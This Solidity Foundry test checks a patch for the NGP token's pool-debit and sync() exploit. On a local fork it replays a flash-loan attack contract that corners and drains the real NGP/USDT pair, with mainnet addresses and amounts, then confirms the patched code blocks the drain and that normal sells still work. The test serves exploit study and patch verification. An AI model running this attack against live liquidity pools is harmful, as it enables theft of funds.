// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";
import "../interface.sol";
import {MockFlashloanProvider, IFlashLoanReceiver} from "./NGP_exp.sol";

// Patch verification for the NGP token (Sept 2025) pool-debit + sync() exploit.
//
// The fix (patch/fix.diff): on a sell, Token._update() takes the treasury and reward fees
// from the seller (like the market and burn fees) instead of moving NGP out of the pair,
// and no longer calls pair.sync(). The patched runtime in patch/runtime/<address>.hex is
// the patched source (patch/src/contracts/Token.sol) compiled with the on-chain contract's
// exact compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs and
// is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-09-NGP_exp --match-path test/NGP_patch.sol -vv

interface INGP {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function marketFeeRate() external view returns (uint256);
    function burnFeeRate() external view returns (uint256);
    function treasuryRate() external view returns (uint256);
    function rewardRate() external view returns (uint256);
    function treasuryAddress() external view returns (address);
    function rewardPoolAddress() external view returns (address);
    function marketAddress() external view returns (address);
    function isLpStopBurn() external view returns (bool);
}

address constant NGP_ADDR = 0xd2F26200cD524dB097Cf4ab7cC2E5C38aB6ae5c9;
address constant USDT_ADDR = 0x55d398326f99059fF775485246999027B3197955;
address constant ROUTER_ADDR = 0x10ED43C718714eb63d5aA57B78B54704E256024E;
address constant PAIR_ADDR = 0x20cAb54946D070De7cc7228b62f213Fccf3ffb1E;
address constant DEAD = 0x000000000000000000000000000000000000dEaD;

/// The DeFiHackLabs attack from test/NGP_exp.sol (flashloanCallback), moved into its own
/// contract so it can run against both versions. Same calls, same amounts.
contract NGPAttacker is IFlashLoanReceiver {
    IERC20 constant usdt = IERC20(USDT_ADDR);
    INGP constant ngp = INGP(NGP_ADDR);
    IPancakeRouter constant router = IPancakeRouter(payable(ROUTER_ADDR));
    uint256 constant FLASHLOAN_AMOUNT = 211_000_000 * 10 ** 18;
    MockFlashloanProvider public immutable provider;

    constructor(MockFlashloanProvider _provider) {
        provider = _provider;
    }

    function run() external {
        provider.aggregateFlashloan();
    }

    function flashloanCallback() external {
        usdt.approve(address(router), type(uint256).max);
        ngp.approve(address(router), type(uint256).max);

        address[] memory path = new address[](2);
        path[0] = USDT_ADDR;
        path[1] = NGP_ADDR;
        router.swapExactTokensForTokensSupportingFeeOnTransferTokens(FLASHLOAN_AMOUNT, 0, path, DEAD, block.timestamp);

        path[0] = NGP_ADDR;
        path[1] = USDT_ADDR;
        router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            ngp.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );

        usdt.transfer(address(provider), FLASHLOAN_AMOUNT);
    }
}

contract NGPPatchTest is Test {
    uint256 constant FLASHLOAN_AMOUNT = 211_000_000 * 10 ** 18;
    uint256 constant PREPARATION_NGP_AMOUNT = 1_350_000 * 10 ** 18;
    uint256 constant RATIO_PRECISION = 100 * 1e3;
    string constant PATCHED_RUNTIME = "patch/runtime/0xd2f26200cd524db097cf4ab7cc2e5c38ab6ae5c9.hex";

    IERC20 usdt = IERC20(USDT_ADDR);
    INGP ngp = INGP(NGP_ADDR);
    IPancakePair pair = IPancakePair(PAIR_ADDR);
    IPancakeRouter router = IPancakeRouter(payable(ROUTER_ADDR));

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 61515895 - 1);
        vm.label(NGP_ADDR, "NGP Token");
        vm.label(USDT_ADDR, "USDT");
        vm.label(PAIR_ADDR, "Pair");
        vm.label(ROUTER_ADDR, "Router");
    }

    function _applyPatch() internal {
        vm.etch(NGP_ADDR, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttack() internal returns (NGPAttacker attacker, MockFlashloanProvider provider) {
        provider = new MockFlashloanProvider{salt: bytes32(uint256(0x4e4750))}();
        attacker = new NGPAttacker{salt: bytes32(uint256(0x4e4750))}(provider);
        deal(USDT_ADDR, address(provider), FLASHLOAN_AMOUNT);
        deal(NGP_ADDR, address(attacker), PREPARATION_NGP_AMOUNT);
        vm.label(address(attacker), "Attacker");
        vm.label(address(provider), "Mock Flashloan Provider");
    }

    function _reserves() internal view returns (uint256 usdtReserve, uint256 ngpReserve) {
        (uint112 r0, uint112 r1,) = pair.getReserves(); // token0 = USDT, token1 = NGP
        return (r0, r1);
    }

    /// Control: on the original code the same attack nets ~493,467 USDT out of the pair.
    function test_vulnerable_exploitDrainsPair() public {
        (NGPAttacker attacker,) = _deployAttack();
        uint256 pairUsdtBefore = usdt.balanceOf(PAIR_ADDR);
        attacker.run();
        uint256 profit = usdt.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT after", usdt.balanceOf(PAIR_ADDR), 18);
        assertGt(profit, 490_000 ether, "vulnerable NGP lets the attacker drain the pair");
        assertLt(usdt.balanceOf(PAIR_ADDR), pairUsdtBefore - 490_000 ether, "pair lost its USDT");
    }

    /// Patched: the kill sell no longer collapses the NGP reserve, so it returns far less
    /// than the 211M USDT spent on the corner buy and the flash-loan repayment reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (NGPAttacker attacker, MockFlashloanProvider provider) = _deployAttack();
        uint256 pairUsdtBefore = usdt.balanceOf(PAIR_ADDR);
        uint256 pairNgpBefore = ngp.balanceOf(PAIR_ADDR);
        (uint256 rUsdtBefore, uint256 rNgpBefore) = _reserves();

        // Dry run (state rolled back) to log how far the patched sell falls short of the loan.
        uint256 snap = vm.snapshotState();
        vm.prank(address(provider));
        usdt.transfer(address(attacker), FLASHLOAN_AMOUNT);
        vm.startPrank(address(attacker));
        usdt.approve(ROUTER_ADDR, type(uint256).max);
        ngp.approve(ROUTER_ADDR, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = USDT_ADDR;
        path[1] = NGP_ADDR;
        router.swapExactTokensForTokensSupportingFeeOnTransferTokens(FLASHLOAN_AMOUNT, 0, path, DEAD, block.timestamp);
        (, uint256 rNgpCornered) = _reserves();
        path[0] = NGP_ADDR;
        path[1] = USDT_ADDR;
        router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            PREPARATION_NGP_AMOUNT, 0, path, address(attacker), block.timestamp
        );
        vm.stopPrank();
        (, uint256 rNgpAfterSell) = _reserves();
        emit log_named_decimal_uint("patched: pair NGP reserve after corner buy", rNgpCornered, 18);
        emit log_named_decimal_uint("patched: pair NGP reserve after kill sell", rNgpAfterSell, 18);
        emit log_named_decimal_uint("patched: kill sell pays out (USDT)", usdt.balanceOf(address(attacker)), 18);
        assertGe(rNgpAfterSell, rNgpCornered, "a sell must never shrink the pair's NGP reserve");
        assertLt(usdt.balanceOf(address(attacker)), FLASHLOAN_AMOUNT, "sell cannot cover the loan");
        vm.revertToState(snap);

        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.run();

        (uint256 rUsdtAfter, uint256 rNgpAfter) = _reserves();
        assertEq(usdt.balanceOf(address(attacker)), 0, "attacker gains no USDT");
        assertEq(usdt.balanceOf(PAIR_ADDR), pairUsdtBefore, "pair keeps its USDT");
        assertEq(ngp.balanceOf(PAIR_ADDR), pairNgpBefore, "pair keeps its NGP");
        assertEq(rUsdtAfter, rUsdtBefore);
        assertEq(rNgpAfter, rNgpBefore);
    }

    /// The four sell fees for `amount`, as Token._update() computes them, and the net into the pair.
    function _sellSplit(uint256 amount) internal view returns (uint256 treasuryFee, uint256 rewardFee, uint256 intoPair) {
        uint256 marketFee = amount * ngp.marketFeeRate() / RATIO_PRECISION;
        uint256 burnFee = amount * ngp.burnFeeRate() / RATIO_PRECISION;
        treasuryFee = amount * ngp.treasuryRate() / RATIO_PRECISION;
        rewardFee = amount * ngp.rewardRate() / RATIO_PRECISION;
        intoPair = amount - marketFee - burnFee - treasuryFee - rewardFee;
    }

    /// The patched token still sells normally: the seller pays all four fees out of the sold
    /// amount, the treasury and reward pool get their shares, the pair only ever gains NGP.
    struct SellState {
        uint256 treasury; // NGP balance of treasuryAddress
        uint256 reward; // NGP balance of rewardPoolAddress
        uint256 pairNgp; // NGP balance of the pair
        uint256 rUsdt; // pair reserve0
        uint256 rNgp; // pair reserve1
    }

    function _sellState() internal view returns (SellState memory st) {
        st.treasury = ngp.balanceOf(ngp.treasuryAddress());
        st.reward = ngp.balanceOf(ngp.rewardPoolAddress());
        st.pairNgp = ngp.balanceOf(PAIR_ADDR);
        (st.rUsdt, st.rNgp) = _reserves();
    }

    function _sell(address seller, uint256 amount) internal {
        vm.startPrank(seller);
        ngp.approve(ROUTER_ADDR, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = NGP_ADDR;
        path[1] = USDT_ADDR;
        router.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, seller, block.timestamp);
        vm.stopPrank();
    }

    function test_patched_sellChargesSellerAndKeepsPairReserve() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 amount = 10_000 ether;
        deal(NGP_ADDR, alice, amount);

        SellState memory b = _sellState();
        (uint256 treasuryFee, uint256 rewardFee, uint256 intoPair) = _sellSplit(amount);
        _sell(alice, amount);
        SellState memory a = _sellState();
        uint256 expectedOut = router.getAmountOut(intoPair, b.rNgp, b.rUsdt);

        emit log_named_decimal_uint("patched sell: NGP sold", amount, 18);
        emit log_named_decimal_uint("patched sell: NGP into the pair", intoPair, 18);
        emit log_named_decimal_uint("patched sell: treasury fee", treasuryFee, 18);
        emit log_named_decimal_uint("patched sell: reward fee", rewardFee, 18);
        emit log_named_decimal_uint("patched sell: USDT received", usdt.balanceOf(alice), 18);

        assertEq(ngp.balanceOf(alice), 0, "seller paid the whole amount");
        assertEq(a.treasury, b.treasury + treasuryFee, "treasury fee paid by the seller");
        assertEq(a.reward, b.reward + rewardFee, "reward fee paid by the seller");
        assertEq(a.pairNgp, b.pairNgp + intoPair, "pair only gains NGP");
        assertEq(a.rNgp, b.rNgp + intoPair, "NGP reserve grows by the net amount");
        assertEq(usdt.balanceOf(alice), expectedOut, "priced against the untouched reserve");
        assertEq(a.rUsdt, b.rUsdt - expectedOut);
        assertGe(a.rUsdt * a.rNgp, b.rUsdt * b.rNgp, "k does not shrink");
    }
}
